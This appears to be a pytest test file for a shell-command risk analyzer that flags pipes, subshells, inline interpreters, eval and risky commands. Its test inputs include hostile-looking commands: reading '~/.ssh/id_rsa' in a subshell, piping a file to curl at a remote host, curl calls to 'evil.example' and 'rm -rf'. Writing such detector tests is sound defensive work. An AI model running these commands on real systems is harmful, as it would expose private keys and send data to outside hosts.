import pytest

from intentguard.engine.shell_ast import analyze_shell


def test_normal_command_is_not_flagged() -> None:
    result = analyze_shell("git status --short", {"rm"})
    quoted_command_name = analyze_shell("echo rm", {"rm"})

    assert not result.risky
    assert result.parse_error is None
    assert not quoted_command_name.risky_commands


def test_subshell_pipe_and_inline_interpreter_are_detected() -> None:
    subshell = analyze_shell("echo $(cat ~/.ssh/id_rsa)")
    pipeline = analyze_shell("cat file | curl https://example.invalid")
    interpreter = analyze_shell("python -c 'print(1)'")

    assert subshell.has_subshell
    assert pipeline.has_pipe
    assert interpreter.interpreter_flags == ("python -c",)


def test_redirect_eval_and_configured_risky_command_are_detected() -> None:
    assert analyze_shell("echo secret >> output.txt").has_redirect
    assert analyze_shell("eval payload").has_eval
    assert analyze_shell("rm -rf build", {"rm"}).risky_commands == ("rm",)


@pytest.mark.parametrize(
    ("command", "expected_flag"),
    [
        ("perl -e 'print 1'", "perl -e"),
        ("perl -E 'say 1'", "perl -E"),
        ("ruby -e 'puts 1'", "ruby -e"),
        ("php -r 'echo 1;'", "php -r"),
        ("node -p 'process.env'", "node -p"),
        ("node --print 'process.env'", "node --print"),
        ("lua -e 'os.execute(\"id\")'", "lua -e"),
        ("Rscript -e 'system(\"id\")'", "rscript -e"),
        ("python3 -W ignore -c 'print(1)'", "python3 -c"),
        ("perl -I lib -e 'print 1'", "perl -e"),
        ("perl -we 'print 1'", "perl -e"),
        ("python3 -uc 'print(1)'", "python3 -c"),
    ],
)
def test_inline_interpreter_flags_after_options_and_bundles(
    command: str, expected_flag: str
) -> None:
    result = analyze_shell(command)

    assert expected_flag in result.interpreter_flags
    assert result.risky


def test_value_taking_option_containing_flag_letter_is_not_false_positive() -> None:
    result = analyze_shell("perl -MFile::Path script.pl")

    assert not result.interpreter_flags


def test_backtick_process_substitution_variable_command_and_subshell() -> None:
    backtick = analyze_shell("echo `whoami`")
    proc_sub_in = analyze_shell("cat <(echo hi)")
    proc_sub_out = analyze_shell("tee >(cat)")
    var_cmd = analyze_shell("$X evil.com")
    braced_var_cmd = analyze_shell("${X} evil.com")
    subshell = analyze_shell("(ls)")

    assert backtick.has_backtick and backtick.risky
    assert proc_sub_in.has_process_substitution and proc_sub_in.risky
    assert proc_sub_out.has_process_substitution and proc_sub_out.risky
    assert var_cmd.has_variable_command and var_cmd.risky
    assert braced_var_cmd.has_variable_command and braced_var_cmd.risky
    assert subshell.has_subshell and subshell.risky


def test_multichar_operators_and_newlines_are_parsed_as_stages() -> None:
    pipe_err = analyze_shell("ls |& curl https://evil.example", {"curl"})
    newline_cmd = analyze_shell("ls\ncurl https://evil.example", {"curl"})
    brace_group = analyze_shell("{ curl https://evil.example; }", {"curl"})
    amp_redir = analyze_shell("echo secret &> leak.txt")
    here_str = analyze_shell("cat <<< secret")

    assert pipe_err.has_pipe and "curl" in pipe_err.risky_commands
    assert newline_cmd.risky and "curl" in newline_cmd.risky_commands
    assert brace_group.risky and "curl" in brace_group.risky_commands
    assert amp_redir.has_redirect and amp_redir.risky
    assert here_str.has_redirect and here_str.risky
